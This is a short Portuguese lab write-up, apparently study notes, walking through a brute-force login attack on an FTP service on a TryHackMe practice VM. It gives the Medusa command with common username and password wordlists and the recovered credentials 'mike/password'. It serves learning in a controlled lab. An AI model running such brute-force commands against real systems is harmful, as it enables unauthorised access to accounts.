# Relatório e passo-a-passo da exploração de um serviço FTP
## Disclaimer:
Todas as atividades foram praticadas dentro da legalidade, em ambiente controlado e próprio para estudos

## Ferramentas utilizadas:
- PC da Xuxa com Linux Mint
- Medusa
- Nmap
- Wordlists de usuários e senhas comuns, disponibilizadas gratuitamente no GitHub
- FTP (já vem instalado no Mint)
- VM vulnerável do lab Network Services da TryHackMe <https://tryhackme.com/room/networkservices>

### Wordlist de usuários comuns:
<https://github.com/danielmiessler/SecLists/blob/master/Usernames/cirt-default-usernames.txt>

### Wordlist de senhas comuns:
<https://github.com/danielmiessler/SecLists/blob/master/Passwords/Common-Credentials/500-worst-passwords.txt>
<https://github.com/danielmiessler/SecLists/blob/master/Passwords/Common-Credentials/10k-most-common.txt>

## Passo-a-passo:
1. Instalação da Medusa
   - `sudo apt update`
   - `sudo apt install medusa`
2. Instalação do Nmap
   - `sudo apt install nmap`
4. Verificação da existência do FTP:
   - `ftp -?`
5. Instanciação da VM na TryHackMe
6. Teste de conexão com a VM:
   - `ping \<IP da VM>`
7. Comando para testar logins e senhas pelo medusa
   - `medusa -h 10.65.182.205 -U usernames.txt -P 500-pass.txt -M ftp -t 12`
8. Login e senha encontrados: mike - password
9. Testando o login manual no FTP com as credenciais encontradas no bruteforce
    - `ftp 10.65.182.205`
    - `name: mike`
    - `password: password`
    - `230 Login successful.`
